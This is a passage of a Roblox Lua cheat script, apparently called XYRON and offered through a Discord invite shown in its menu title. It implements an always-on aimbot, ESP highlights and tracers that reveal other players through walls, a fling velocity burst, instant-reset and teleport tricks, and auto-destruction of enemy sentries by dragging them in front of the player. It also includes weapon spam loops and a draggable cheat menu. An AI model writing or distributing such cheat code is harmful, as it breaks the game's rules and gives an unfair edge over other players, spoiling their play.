	-- LUÔN BẬT tool aimbot
	aimOn = true
	St.toolAim = true
	local char = LP.Character
	if char then pcall(watchTools, char) end
	local bp = LP:FindFirstChild("Backpack")
	if bp then pcall(watchTools, bp) end
	saveCfg()
end
-- boot tool aim
task.defer(function()
	aimOn = true
	St.toolAim = true
	pcall(function()
if LP.Character then watchTools(LP.Character) end
if LP.Backpack then watchTools(LP.Backpack) end
	end)
end)

----------------------------------------------------------------
-- DROP JUMP / STAND (ryx Clean)
----------------------------------------------------------------
local dropActive = false
local DROP_SPD, DROP_DUR = 200, 0.28
function runDrop()
	if dropActive then return end
	local char = LP.Character
	local root = char and char:FindFirstChild("HumanoidRootPart")
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not root or not hum then return end
	local mode = tonumber(St.dropMode) or 2
	if mode == 1 then
-- Stand / Fling style burst
dropActive = true
local t0 = tick()
local conn
conn = RS.Heartbeat:Connect(function()
if not dropActive or tick() - t0 > 0.25 then
if conn then conn:Disconnect() end
dropActive = false
if root and root.Parent then
root.AssemblyLinearVelocity = Vector3.zero
end
return
end
local r = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not r then return end
local v = Vector3.new(0, r.AssemblyLinearVelocity.Y, 0)
r.AssemblyLinearVelocity = v * 10000 + Vector3.new(0, 10000, 0)
end)
return
	end
	-- Jump ascend
	dropActive = true
	local t0 = tick()
	local conn
	conn = RS.Heartbeat:Connect(function()
local c = LP.Character
local r = c and c:FindFirstChild("HumanoidRootPart")
if not r or not dropActive then
if conn then conn:Disconnect() end
dropActive = false
return
end
if tick() - t0 >= DROP_DUR then
if conn then conn:Disconnect() end
local rp = RaycastParams.new()
rp.FilterDescendantsInstances = { c }
rp.FilterType = Enum.RaycastFilterType.Exclude
local rr = workspace:Raycast(r.Position, Vector3.new(0, -3000, 0), rp)
if rr then
local h2 = c:FindFirstChildOfClass("Humanoid")
local off = ((h2 and h2.HipHeight) or 2) + (r.Size.Y / 2)
r.CFrame = CFrame.new(r.Position.X, rr.Position.Y + off, r.Position.Z)
end
r.AssemblyLinearVelocity = Vector3.zero
r.AssemblyAngularVelocity = Vector3.zero
dropActive = false
return
end
r.AssemblyLinearVelocity = Vector3.new(r.AssemblyLinearVelocity.X, DROP_SPD, r.AssemblyLinearVelocity.Z)
	end)
end

----------------------------------------------------------------
-- INSTA RESET V1 / V2 (RYX)
----------------------------------------------------------------
local _resetBusy = false
local _resetCD = false
local INST_V2_POS = CFrame.new(2000.5, 9911.9, 4000.2)
function InstaResetV2()
	if _resetBusy then return end
	local char = LP.Character
	local hrp = char and char:FindFirstChild("HumanoidRootPart")
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hrp or not hum then return end
	_resetBusy = true
	local cam = workspace.CurrentCamera
	local lockCF = cam and cam.CFrame
	pcall(function()
if cam then cam.CameraType = Enum.CameraType.Scriptable; cam.CFrame = lockCF end
RS:BindToRenderStep("XYRONInstaV2Cam", Enum.RenderPriority.Camera.Value + 1, function()
pcall(function()
if cam then cam.CameraType = Enum.CameraType.Scriptable; if lockCF then cam.CFrame = lockCF end end
local ac = LP.Character
local ah = ac and ac:FindFirstChild("HumanoidRootPart")
if ah then
ah.AssemblyLinearVelocity = Vector3.zero
ah.CFrame = INST_V2_POS
end
end)
end)
	end)
	local conn
	conn = LP.CharacterAdded:Connect(function(newChar)
if conn then conn:Disconnect() end
pcall(function() RS:UnbindFromRenderStep("XYRONInstaV2Cam") end)
local nh = newChar:WaitForChild("Humanoid", 5)
task.wait(0.05)
pcall(function()
if cam and nh then cam.CameraSubject = nh; cam.CameraType = Enum.CameraType.Custom end
end)
_resetBusy = false
	end)
	task.delay(8, function()
if _resetBusy then
pcall(function() RS:UnbindFromRenderStep("XYRONInstaV2Cam") end)
_resetBusy = false
end
	end)
end

function InstaResetV1()
	-- V1: HipHeight kill — KHÔNG khóa camera, vẫn xoay ngang/dọc bình thường
	if _resetCD then return end
	local character = LP.Character
	local humanoid = character and character:FindFirstChildOfClass("Humanoid")
	local hrp = character and character:FindFirstChild("HumanoidRootPart")
	if not character or not humanoid or not hrp then return end
	_resetCD = true
	_resetBusy = true
	local originalHip = humanoid.HipHeight
	local cam = workspace.CurrentCamera

	-- Giữ camera Custom — người chơi tự xoay, không Scriptable / không BindToRenderStep
	pcall(function()
if cam then
cam.CameraType = Enum.CameraType.Custom
if humanoid then cam.CameraSubject = humanoid end
end
pcall(function() RS:UnbindFromRenderStep("XYRONInstaV1Cam") end)
pcall(function() RS:UnbindFromRenderStep("XYRONInstaV2Cam") end)
	end)

	local charConn
	charConn = LP.CharacterAdded:Connect(function(newChar)
if charConn then charConn:Disconnect() end
local nh = newChar:WaitForChild("Humanoid", 5)
task.wait(0.05)
pcall(function()
local c = workspace.CurrentCamera
if c and nh then
c.CameraSubject = nh
c.CameraType = Enum.CameraType.Custom
end
end)
_resetCD = false
_resetBusy = false
	end)

	task.spawn(function()
local attempts = 0
while character and character.Parent and humanoid and attempts < 40 do
if LP.Character ~= character then break end
pcall(function()
humanoid.PlatformStand = false
humanoid.Sit = false
pcall(function() humanoid:ChangeState(Enum.HumanoidStateType.GettingUp) end)
pcall(function() humanoid:ChangeState(Enum.HumanoidStateType.Running) end)
humanoid.HipHeight = 1e30
humanoid.AutoRotate = true
local rp = character:FindFirstChild("HumanoidRootPart")
if rp then rp.CanCollide = false end
for _, part in ipairs(character:GetChildren()) do
if part:IsA("BasePart") and part.Name ~= "HumanoidRootPart" then
part.CanCollide = false
end
end
-- camera vẫn Custom mỗi frame (phòng script khác đổi)
if cam then
cam.CameraType = Enum.CameraType.Custom
cam.CameraSubject = humanoid
end
end)
if humanoid.Health <= 0 or humanoid:GetState() == Enum.HumanoidStateType.Dead then break end
attempts = attempts + 1
task.wait(0.05)
end
if character and character.Parent and humanoid and humanoid.Health > 0 then
pcall(function() humanoid.Health = 0 end)
end
if character and character.Parent and humanoid then
pcall(function()
humanoid.HipHeight = originalHip
local rp = character:FindFirstChild("HumanoidRootPart")
if rp then rp.CanCollide = true end
end)
end
task.delay(5, function()
if _resetBusy then
_resetCD = false
_resetBusy = false
end
end)
	end)
end

function doInstaReset()
	if St.instaMode == "V2" then InstaResetV2() else InstaResetV1() end
end

----------------------------------------------------------------
-- TP DOWN (RYX)
----------------------------------------------------------------
function doTPDown(force)
	local char = LP.Character
	local hrp = char and char:FindFirstChild("HumanoidRootPart")
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hrp or not hum or hum.Health <= 0 then return end
	if not force then
if hum.FloorMaterial ~= Enum.Material.Air then return end
if hrp.Position.Y < 20 then return end
	end
	hrp.CFrame = CFrame.new(hrp.Position.X, -7, hrp.Position.Z)
* CFrame.Angles(0, select(2, hrp.CFrame:ToEulerAnglesYXZ()), 0)
	hrp.AssemblyLinearVelocity = Vector3.zero
end

----------------------------------------------------------------
-- ESP + TRACER + ANTI LAG
----------------------------------------------------------------
local ESP = { on = false, data = {}, conns = {} }
function espCleanup(plr)
	local d = ESP.data[plr]
	if not d then return end
	pcall(function() if d.hl then d.hl:Destroy() end end)
	pcall(function() if d.bb then d.bb:Destroy() end end)
	pcall(function() if d.tracer then d.tracer:Remove() end end)
	ESP.data[plr] = nil
end
function espSetup(plr, char)
	if not ESP.on or plr == LP or not char then return end
	espCleanup(plr)
	local hrp = char:FindFirstChild("HumanoidRootPart") or char:WaitForChild("HumanoidRootPart", 3)
	local head = char:FindFirstChild("Head")
	if not hrp then return end
	local hl = Instance.new("Highlight")
	hl.Adornee = char
	hl.FillColor = Color3.fromRGB(35, 35, 35)
	hl.FillTransparency = 0.7
	hl.OutlineColor = Color3.fromRGB(255, 255, 255)
	hl.OutlineTransparency = 0
	hl.DepthMode = Enum.HighlightDepthMode.AlwaysOnTop
	hl.Parent = char
	local bb, tracer
	if head then
bb = Instance.new("BillboardGui")
bb.Adornee = head
bb.Size = UDim2.new(0, 100, 0, 20)
bb.StudsOffset = Vector3.new(0, 2.5, 0)
bb.AlwaysOnTop = true
bb.Parent = head
local t = Instance.new("TextLabel", bb)
t.Size = UDim2.new(1, 0, 1, 0)
t.BackgroundTransparency = 1
t.Text = plr.DisplayName or plr.Name
t.TextColor3 = Color3.new(1, 1, 1)
t.TextSize = 12
t.Font = Enum.Font.GothamBold
t.TextStrokeTransparency = 0.5
	end
	if St.tracer then
tracer = Drawing and Drawing.new and Drawing.new("Line")
if tracer then
tracer.Thickness = 1
tracer.Color = Color3.fromRGB(255, 255, 255)
tracer.Visible = true
end
	end
	ESP.data[plr] = { hl = hl, bb = bb, tracer = tracer, hrp = hrp }
end
function startESP()
	if ESP.on then return end
	ESP.on = true
	for _, plr in ipairs(Players:GetPlayers()) do
if plr ~= LP and plr.Character then espSetup(plr, plr.Character) end
table.insert(ESP.conns, plr.CharacterAdded:Connect(function(c)
task.defer(espSetup, plr, c)
end))
	end
	table.insert(ESP.conns, Players.PlayerAdded:Connect(function(plr)
table.insert(ESP.conns, plr.CharacterAdded:Connect(function(c)
task.defer(espSetup, plr, c)
end))
	end))
	table.insert(ESP.conns, RS.RenderStepped:Connect(function()
if not St.tracer then return end
local cam = workspace.CurrentCamera
local my = LP.Character and LP.Character:FindFirstChild("HumanoidRootPart")
if not cam or not my then return end
local origin = cam:WorldToViewportPoint(my.Position)
for plr, d in pairs(ESP.data) do
if d.tracer and d.hrp and d.hrp.Parent then
local p, onScreen = cam:WorldToViewportPoint(d.hrp.Position)
d.tracer.From = Vector2.new(origin.X, origin.Y)
d.tracer.To = Vector2.new(p.X, p.Y)
d.tracer.Visible = onScreen and p.Z > 0
elseif d.tracer then
d.tracer.Visible = false
end
end
	end))
end
function stopESP()
	ESP.on = false
	for _, c in ipairs(ESP.conns) do pcall(function() c:Disconnect() end) end
	ESP.conns = {}
	for plr in pairs(ESP.data) do espCleanup(plr) end
end
function setESP(on)
	St.esp = on
	if on then startESP() else stopESP() end
	saveCfg()
end
function setTracer(on)
	St.tracer = on
	if St.esp then stopESP(); startESP() end
	saveCfg()
end

-- Anti Lag (RYX simplified)
local antiLagConn = nil
function applyDerender(obj)
	pcall(function()
if obj:IsA("Accessory") or obj:IsA("Hat") then
obj:Destroy()
elseif obj:IsA("BasePart") then
obj.Material = Enum.Material.Plastic
obj.Reflectance = 0
obj.CastShadow = false
elseif obj:IsA("Decal") or obj:IsA("Texture") then
obj.Transparency = 1
elseif obj:IsA("ParticleEmitter") or obj:IsA("Trail") or obj:IsA("Beam")
or obj:IsA("Fire") or obj:IsA("Smoke") or obj:IsA("Sparkles") then
obj.Enabled = false
end
	end)
end
function setAntiLag(on)
	St.antiLag = on
	if on then
Lighting.GlobalShadows = false
Lighting.FogEnd = 1e10
Lighting.Brightness = 0
for _, e in pairs(Lighting:GetChildren()) do
if e:IsA("BlurEffect") or e:IsA("BloomEffect") or e:IsA("SunRaysEffect")
or e:IsA("ColorCorrectionEffect") or e:IsA("DepthOfFieldEffect") then
pcall(function() e.Enabled = false end)
end
end
for _, obj in ipairs(workspace:GetDescendants()) do applyDerender(obj) end
if antiLagConn then antiLagConn:Disconnect() end
antiLagConn = workspace.DescendantAdded:Connect(applyDerender)
	else
if antiLagConn then antiLagConn:Disconnect() antiLagConn = nil end
Lighting.GlobalShadows = true
Lighting.FogEnd = 100000
Lighting.Brightness = 2
	end
	saveCfg()
end


----------------------------------------------------------------
-- INFINITE JUMP (RYX BloodHounds hold)
----------------------------------------------------------------
local InfJump = { enabled = false, conn = nil, last = 0 }
-- (InfJump moved above with BloodHounds speed)

-- AUTO DESTROY SENTRY (full from AutoDestroyTurret)
----------------------------------------------------------------
local GTurret = { AutoDestroyTurret = false }
local turretBusy = setmetatable({}, { __mode = "k" })
local turretQueued = setmetatable({}, { __mode = "k" })
local turretCD = setmetatable({}, { __mode = "k" })
local activeTurretAtk = 0
function isEnemyTurret(obj)
	if not obj or not obj:IsA("BasePart") then return false end
	local name, nameLower = obj.Name, obj.Name:lower()
	local ownerId = name:match("^Sentry_(%d+)$") or name:match("^sentry_(%d+)$")
	if not ownerId then
ownerId = name:match("^CandySentry_(%d+)$") or name:match("^Candy_Sentry_(%d+)$")
or name:match("^candy_sentry_(%d+)$") or nameLower:match("^candy[_%-]?sentry_(%d+)$")
	end
	if not ownerId and nameLower:find("candy") and nameLower:find("sentry") then
ownerId = name:match("(%d+)$")
	end
	if not ownerId then ownerId = name:match("^[Tt]urret_(%d+)$") end
	if not ownerId and nameLower:find("sentry") then ownerId = name:match("(%d+)$") end
	return ownerId ~= nil and tostring(ownerId) ~= tostring(LP.UserId)
end
function setTurretNoClip(turret)
	if not isEnemyTurret(turret) then return end
	pcall(function()
turret.CanCollide = false
turret.Anchored = true
turret.AssemblyLinearVelocity = Vector3.zero
turret.AssemblyAngularVelocity = Vector3.zero
	end)
end
function getTurretTimeLabel(turret)
	if not turret or not turret.Parent then return nil end
	local sf = turret:FindFirstChild("SetupFrame")
	local mf = sf and sf:FindFirstChild("MainFrame")
	local tl = mf and mf:FindFirstChild("Time")
	if tl and tl:IsA("TextLabel") then return tl end
	for _, d in ipairs(turret:GetDescendants()) do
if d:IsA("TextLabel") then
local n = d.Name:lower()
if n == "time" or n == "timer" or n == "countdown" then return d end
end
	end
	return nil
end
function shouldAttackTurret(turret)
	if LP:GetAttribute("Stealing") ~= nil then return false end
	if not isEnemyTurret(turret) then return false end
	setTurretNoClip(turret)
	local timeLabel = getTurretTimeLabel(turret)
	if timeLabel then
local ok, text = pcall(function() return timeLabel.Text end)
if not ok then return false end
text = tostring(text or ""):gsub("^%s+", ""):gsub("%s+$", "")
if text == "" then return false end
if string.find(text, "^%d+%s*[sS]!?$") or string.find(text, "^%d+$") then return true end
return false
	end
	return true
end
function bringTurretInFront(turret, hrp)
	if not turret or not hrp then return end
	local forward = hrp.CFrame.LookVector
	local targetPos = hrp.Position + forward * 2.8 + Vector3.new(0, 1.15, 0)
	pcall(function()
turret.AssemblyLinearVelocity = Vector3.zero
turret.CFrame = CFrame.lookAt(targetPos, targetPos + forward)
	end)
end
function findBat()
	local char = LP.Character
	if not char then return nil end
	local bat = char:FindFirstChild("Bat") or LP.Backpack:FindFirstChild("Bat")
	if bat then return bat end
	for _, t in ipairs(char:GetChildren()) do
if t:IsA("Tool") and t.Name:lower():find("bat") then return t end
	end
	for _, t in ipairs(LP.Backpack:GetChildren()) do
if t:IsA("Tool") and t.Name:lower():find("bat") then return t end
	end
	return nil
end
function ensureBat(hum, char)
	local held = char:FindFirstChildOfClass("Tool")
	if held and (held.Name == "Bat" or held.Name:lower():find("bat")) then return held end
	local bat = findBat()
	if not bat then return nil end
	pcall(function() hum:EquipTool(bat) end)
	return char:FindFirstChild("Bat") or bat
end
function attackTurret(turret)
	local now = os.clock()
	if turretBusy[turret] or turretQueued[turret] then return end
	if activeTurretAtk >= 2 then return end
	if not shouldAttackTurret(turret) then return end
	if (turretCD[turret] or 0) > now then return end
	turretQueued[turret] = true
	turretCD[turret] = now + 0.15
	task.spawn(function()
turretQueued[turret] = nil
if activeTurretAtk >= 2 or turretBusy[turret] or not shouldAttackTurret(turret) then return end
activeTurretAtk = activeTurretAtk + 1
turretBusy[turret] = true
pcall(function()
local attempts, batReady = 0, false
while attempts < 18 and GTurret.AutoDestroyTurret do
if not turret or not turret.Parent or not shouldAttackTurret(turret) then break end
local char = LP.Character
local hrp = char and char:FindFirstChild("HumanoidRootPart")
local hum = char and char:FindFirstChildOfClass("Humanoid")
if not hrp or not hum or hum.Health <= 0 then break end
local okD, dist = pcall(function() return (turret.Position - hrp.Position).Magnitude end)
if okD and dist > 250 then break end
setTurretNoClip(turret)
bringTurretInFront(turret, hrp)
local bat
if not batReady then
bat = ensureBat(hum, char)
batReady = bat ~= nil
else
bat = char:FindFirstChild("Bat") or findBat()
local held = char:FindFirstChildOfClass("Tool")
if held and held.Name ~= "Bat" and not held.Name:lower():find("bat") then break end
end
if bat then pcall(function() bat:Activate() end) end
attempts = attempts + 1
task.wait(0.045)
end
end)
turretBusy[turret] = nil
activeTurretAtk = math.max(0, activeTurretAtk - 1)
	end)
end
workspace.DescendantAdded:Connect(function(obj)
	if isEnemyTurret(obj) then setTurretNoClip(obj) end
	if GTurret.AutoDestroyTurret and shouldAttackTurret(obj) then task.defer(attackTurret, obj) end
end)
task.spawn(function()
	while task.wait(0.25) do
if GTurret.AutoDestroyTurret then
local pending = {}
for _, obj in ipairs(workspace:GetDescendants()) do
if isEnemyTurret(obj) then
setTurretNoClip(obj)
if shouldAttackTurret(obj) and not turretBusy[obj] then
table.insert(pending, obj)
end
end
end
local char = LP.Character
local hrp = char and char:FindFirstChild("HumanoidRootPart")
if hrp and #pending > 0 then
table.sort(pending, function(a, b)
return (a.Position - hrp.Position).Magnitude < (b.Position - hrp.Position).Magnitude
end)
for i = 1, math.min(2, #pending) do attackTurret(pending[i]) end
end
end
	end
end)
function setDestroySentry(on)
	St.destroySentry = on and true or false
	GTurret.AutoDestroyTurret = St.destroySentry
	if _G.XYRONRefreshSentryBtn then _G.XYRONRefreshSentryBtn() end
	saveCfg()
end

----------------------------------------------------------------
-- SPAM LASER CAPE / PAINTBALL (activate only, no auto-equip)
----------------------------------------------------------------
local spamConn = nil
function startSpamLoop()
	if spamConn then return end
	spamConn = RS.Heartbeat:Connect(function()
local char = LP.Character
if not char then return end
local tool = char:FindFirstChildOfClass("Tool")
if not tool then return end
local n = tool.Name
if St.spamLaser and n == "Laser Cape" then
if aimOn then overrideMouse() end
pcall(function() tool:Activate() end)
elseif St.spamPaint and n == "Paintball Gun" then
if aimOn then overrideMouse() end
pcall(function() tool:Activate() end)
end
	end)
end
function stopSpamLoopIfIdle()
	if not St.spamLaser and not St.spamPaint then
if spamConn then pcall(function() spamConn:Disconnect() end) spamConn = nil end
	end
end
function setSpamLaser(on)
	St.spamLaser = on and true or false
	if St.spamLaser then startSpamLoop() else stopSpamLoopIfIdle() end
	saveCfg()
end
function setSpamPaint(on)
	St.spamPaint = on and true or false
	if St.spamPaint then startSpamLoop() else stopSpamLoopIfIdle() end
	saveCfg()
end

----------------------------------------------------------------
-- COUNTER: Laser Cape / Boogie Bomb / Swap Body / Equip on Drop
----------------------------------------------------------------
local counterConn = nil
local COUNTER_TOOL_NAMES = {
	laser = { "Laser Cape", "LaserCape", "laser cape" },
	boogie = { "Boogie Bomb", "BoogieBomb", "boogie bomb", "Disco Ball" },
	swap = { "Body Swap Potion", "Swap Body", "Body Swap", "SwapBody", "Potion of Body Swap" },
}

local function findToolByNames(names)
	local char = LP.Character
	local bp = LP:FindFirstChild("Backpack")
	for _, nm in ipairs(names) do
if char then
local t = char:FindFirstChild(nm)
if t and t:IsA("Tool") then return t end
end
if bp then
local t = bp:FindFirstChild(nm)
if t and t:IsA("Tool") then return t end
end
	end
	-- fuzzy
	local function scan(parent)
if not parent then return nil end
for _, ch in ipairs(parent:GetChildren()) do
if ch:IsA("Tool") then
local ln = string.lower(ch.Name)
for _, nm in ipairs(names) do
if ln:find(string.lower(nm), 1, true) then return ch end
end
end
end
return nil
	end
	return scan(char) or scan(bp)
end

local function equipAndActivate(tool)
	if not tool then return end
	local char = LP.Character
	local hum = char and char:FindFirstChildOfClass("Humanoid")
	if not hum then return end
	pcall(function()
if tool.Parent ~= char then
hum:EquipTool(tool)
end
	end)
	task.defer(function()
pcall(function() tool:Activate() end)
	end)
end

function startCounterLoop()
	-- No spam Activate khi chọn counter — chỉ dùng lúc Drop
	if counterConn then
pcall(function() counterConn:Disconnect() end)
counterConn = nil
	end
end

function stopCounterLoopIfIdle()
	if not (St.counterLaser or St.counterBoogie or St.counterSwapBody or St.equipOnDrop) then
if counterConn then pcall(function() counterConn:Disconnect() end) counterConn = nil end
	end
end

local function _counterExclusive(which)
	-- Chỉ 1 counter ON: OFF các cái còn lại
	St.counterLaser = (which == "laser")
	St.counterBoogie = (which == "boogie")
	St.counterSwapBody = (which == "swap")
	if ToggleRefs then
for k, flag in pairs({counterLaser = (which=="laser"), counterBoogie = (which=="boogie"), counterSwapBody = (which=="swap")}) do
local r = ToggleRefs[k]
if r and r.setVisual then pcall(r.setVisual, flag) end
end
	end
end

function setCounterLaser(on)
	if on then
_counterExclusive("laser")
-- chỉ lưu lựa chọn; equip+activate x2 khi Drop
stopCounterLoopIfIdle()
	else
St.counterLaser = false
stopCounterLoopIfIdle()
	end
	saveCfg()
end
function setCounterBoogie(on)
	if on then
_counterExclusive("boogie")
-- chỉ lưu lựa chọn; equip+activate x2 khi Drop
stopCounterLoopIfIdle()
	else
St.counterBoogie = false
stopCounterLoopIfIdle()
	end
	saveCfg()
end
function setCounterSwapBody(on)
	if on then
_counterExclusive("swap")
-- chỉ lưu lựa chọn; equip+activate x2 khi Drop
stopCounterLoopIfIdle()
	else
St.counterSwapBody = false
stopCounterLoopIfIdle()
	end
	saveCfg()
end
function setEquipOnDrop(on)
	St.equipOnDrop = on and true or false
	saveCfg()
end

-- Equip + activate khi Drop xong
_G.XYRONCounterOnDrop = function()
	-- Counter đã chọn: equip 1 + activate 2 khi Drop (Fling & Jump)
	local anyCounter = St.counterLaser or St.counterBoogie or St.counterSwapBody
	if not anyCounter and not St.equipOnDrop then return end
	if _G._RYXCounterDropBusy == true then return end
	_G._RYXCounterDropBusy = true
	task.spawn(function()
local char = LP.Character
local hum = char and char:FindFirstChildOfClass("Humanoid")
local prevTool = char and char:FindFirstChildOfClass("Tool")
local prevName = prevTool and prevTool.Name or nil
task.wait(0.2)
local function runOnce(names)
local tool = findToolByNames(names)
if not tool then return end
equipAndActivate(tool) -- equip + activate #1
task.wait(0.15)
pcall(function() tool:Activate() end) -- activate #2
task.wait(0.1)
end
if St.counterLaser then runOnce(COUNTER_TOOL_NAMES.laser) end
if St.counterBoogie then runOnce(COUNTER_TOOL_NAMES.boogie) end
if St.counterSwapBody then runOnce(COUNTER_TOOL_NAMES.swap) end
task.wait(0.1)
pcall(function()
local c = LP.Character
local h = c and c:FindFirstChildOfClass("Humanoid")
if not h or not prevName then return end
local pl = string.lower(prevName)
local isCounter = false
for _, names in pairs(COUNTER_TOOL_NAMES) do
for _, nm in ipairs(names) do
if pl:find(string.lower(nm), 1, true) then isCounter = true break end
end
if isCounter then break end
end
if not isCounter then
local bp = LP:FindFirstChild("Backpack")
local t = (c and c:FindFirstChild(prevName)) or (bp and bp:FindFirstChild(prevName))
if t and t:IsA("Tool") then h:EquipTool(t) end
end
end)
_G._RYXCounterDropBusy = false
	end)
end

-- Bật toggle Counter: equip 1 + activate 2 (một lần)
_G.XYRONCounterOneShot = function(kind)
	if _G._RYXCounterDropBusy then return end
	_G._RyxCounterDropBusy = true
	task.spawn(function()
local names = COUNTER_TOOL_NAMES[kind]
if not names then _G._RyxCounterDropBusy = false return end
local tool = findToolByNames(names)
if tool then
equipAndActivate(tool)
task.wait(0.15)
pcall(function() tool:Activate() end)
end
_G._RyxCounterDropBusy = false
	end)
end



function corner(p, r)
	local c = Instance.new("UICorner")
	c.CornerRadius = UDim.new(0, r or 10)
	c.Parent = p
	return c
end
function stroke(p, col)
	local s = Instance.new("UIStroke")
	s.Color = col or C.stroke
	s.Thickness = 1
	s.Transparency = 0.35
	s.Parent = p
	return s
end

local Gui = PlayerGui:FindFirstChild("XYRON_ALL_GEARS")
if not Gui then
    Gui = Instance.new("ScreenGui")
    Gui.Name = "XYRON_ALL_GEARS"
    Gui.ResetOnSpawn = false
    Gui.IgnoreGuiInset = true
    Gui.DisplayOrder = 999999
    Gui.Parent = PlayerGui
end

local MW, MH = 310, 380
local Main = Instance.new("Frame")
Main.Name = "Main"
Main.Size = UDim2.new(0, MW, 0, MH)
Main.Position = UDim2.new(0.5, -MW / 2, 0.5, -MH / 2)
Main.BackgroundColor3 = C.bg
Main.BorderSizePixel = 0
Main.ClipsDescendants = true
Main.Active = true
Main.Parent = Gui

-- Menu scale (to/nhỏ menu chính)
local menuScaleObj = Instance.new("UIScale")
menuScaleObj.Name = "XYRONMenuScale"
menuScaleObj.Scale = tonumber(St.menuScale) or 1
menuScaleObj.Parent = Main
function applyMenuScale()
	local sc = math.clamp(tonumber(St.menuScale) or 1, 0.5, 1.5)
	St.menuScale = sc
	if menuScaleObj and menuScaleObj.Parent then
menuScaleObj.Scale = sc
	else
-- fallback: resize Main
local baseW, baseH = 270, 360
Main.Size = UDim2.new(0, math.floor(baseW * sc), 0, math.floor(baseH * sc))
	end
end
pcall(applyMenuScale)
-- restore menu position
pcall(function()
	local p = St._mainPos
	if type(p) == "table" and p[1] ~= nil then
Main.Position = UDim2.new(p[1], p[2], p[3], p[4])
	end
end)

corner(Main, 14)
pcall(function() applyRyxLogoBg(Main, 0.42) end)
local mainStroke = stroke(Main)
mainStroke.Thickness = 2.2
mainStroke.Transparency = 0
-- Empire-style animated outline gradient
do
	local g = Instance.new("UIGradient")
	g.Name = "EmpireOutlineGrad"
	g.Color = ColorSequence.new({
ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
ColorSequenceKeypoint.new(0.15, Color3.fromRGB(221, 221, 221)),
ColorSequenceKeypoint.new(0.35, Color3.fromRGB(205, 205, 205)),
ColorSequenceKeypoint.new(0.55, Color3.fromRGB(191, 191, 191)),
ColorSequenceKeypoint.new(0.75, Color3.fromRGB(210, 210, 210)),
ColorSequenceKeypoint.new(0.90, Color3.fromRGB(226, 226, 226)),
ColorSequenceKeypoint.new(1, Color3.fromRGB(255, 255, 255)),
	})
	g.Parent = mainStroke
	task.spawn(function()
local t0 = tick()
while mainStroke and mainStroke.Parent do
local t = (tick() - t0) * 0.35
g.Rotation = (t * 60) % 360
task.wait(0.03)
end
	end)
end

local Top = Instance.new("Frame")
Top.Size = UDim2.new(1, 0, 0, 36)
Top.BackgroundColor3 = C.bg2
Top.BorderSizePixel = 0
Top.ZIndex = 15
Top.Active = true
Top.Parent = Main
corner(Top, 14)
local topFix = Instance.new("Frame")
topFix.Size = UDim2.new(1, 0, 0, 12)
topFix.Position = UDim2.new(0, 0, 1, -12)
topFix.BackgroundColor3 = C.bg2
topFix.BorderSizePixel = 0
topFix.Parent = Top

local Title = Instance.new("TextLabel")
Title.Size = UDim2.new(1, -80, 1, 0)
Title.Position = UDim2.new(0, 14, 0, 0)
Title.BackgroundTransparency = 1
Title.Text = "https://discord.gg/KhaETjkxs"
Title.TextColor3 = Color3.fromRGB(227, 227, 227)
Title.TextSize = 18
Title.Font = Enum.Font.GothamBlack
Title.TextXAlignment = Enum.TextXAlignment.Left
Title.TextStrokeTransparency = 0.55
Title.TextStrokeColor3 = Color3.fromRGB(210, 210, 210)
Title.Parent = Top
-- gradient chữ menu
local titleGrad = Instance.new("UIGradient")
titleGrad.Color = ColorSequence.new({
	ColorSequenceKeypoint.new(0, Color3.fromRGB(255, 255, 255)),
	ColorSequenceKeypoint.new(0.35, Color3.fromRGB(227, 227, 227)),
	ColorSequenceKeypoint.new(0.65, Color3.fromRGB(215, 215, 215)),
	ColorSequenceKeypoint.new(1, Color3.fromRGB(237, 237, 237)),
})
titleGrad.Parent = Title
task.spawn(function()
	local t0 = tick()
	while Title and Title.Parent do
titleGrad.Offset = Vector2.new((math.sin(tick() - t0) * 0.35), 0)
task.wait(0.03)
	end
end)

-- Close nút nhỏ góc phải (phụ)
local CloseBtn = Instance.new("TextButton")
CloseBtn.Size = UDim2.new(0, 22, 0, 22)
CloseBtn.Position = UDim2.new(1, -28, 0.5, -11)
CloseBtn.BackgroundColor3 = Color3.fromRGB(37, 37, 37)
CloseBtn.Text = "−"
CloseBtn.TextColor3 = C.textDim
CloseBtn.TextSize = 11
CloseBtn.Font = Enum.Font.GothamBold
CloseBtn.AutoButtonColor = false
CloseBtn.Parent = Top
corner(CloseBtn, 6)

-- Helper tròn bên TRÁI menu (LKZ style) — ấn = đóng
local Helper = Instance.new("TextButton")
Helper.Name = "HelperClose"
Helper.Size = UDim2.new(0, 44, 0, 44)
Helper.Position = UDim2.new(0, -52, 0, 8)
Helper.BackgroundColor3 = Color3.fromRGB(19, 19, 19)
Helper.Text = "⚔"
Helper.TextColor3 = C.accent
Helper.TextSize = 18
Helper.Font = Enum.Font.GothamBold
Helper.AutoButtonColor = false
Helper.Parent = Main
corner(Helper, 22)
local hs = Instance.new("UIStroke", Helper)
hs.Color = C.accent
hs.Thickness = 2
hs.Transparency = 0.15

-- Tabs dọc (Clean style) — PC kéo xuống được
local TAB_W = 72
local TabBar = Instance.new("ScrollingFrame")
TabBar.Name = "TabBar"
TabBar.Size = UDim2.new(0, TAB_W, 1, -48)
TabBar.Position = UDim2.new(0, 4, 0, 44)
TabBar.BackgroundColor3 = Color3.fromRGB(14, 14, 14)
TabBar.BackgroundTransparency = 0.25
TabBar.BorderSizePixel = 0
TabBar.ScrollBarThickness = 4
TabBar.ScrollBarImageColor3 = C.accent
TabBar.ScrollingDirection = Enum.ScrollingDirection.Y
TabBar.CanvasSize = UDim2.new(0, 0, 0, 0)
TabBar.AutomaticCanvasSize = Enum.AutomaticSize.Y
TabBar.ZIndex = 20
TabBar.Active = true
TabBar.Selectable = true
TabBar.Parent = Main
corner(TabBar, 8)
local tabList = Instance.new("UIListLayout", TabBar)
tabList.FillDirection = Enum.FillDirection.Vertical
tabList.Padding = UDim.new(0, 4)
tabList.HorizontalAlignment = Enum.HorizontalAlignment.Center
tabList.SortOrder = Enum.SortOrder.LayoutOrder
local tabPad = Instance.new("UIPadding", TabBar)
tabPad.PaddingTop = UDim.new(0, 4)
tabPad.PaddingBottom = UDim.new(0, 6)
tabPad.PaddingLeft = UDim.new(0, 3)
tabPad.PaddingRight = UDim.new(0, 3)

local pages, tabBtns = {}, {}
function makePage(name)
	local sc = Instance.new("ScrollingFrame")
	sc.Name = name
	-- Nội dung bên phải tab dọc
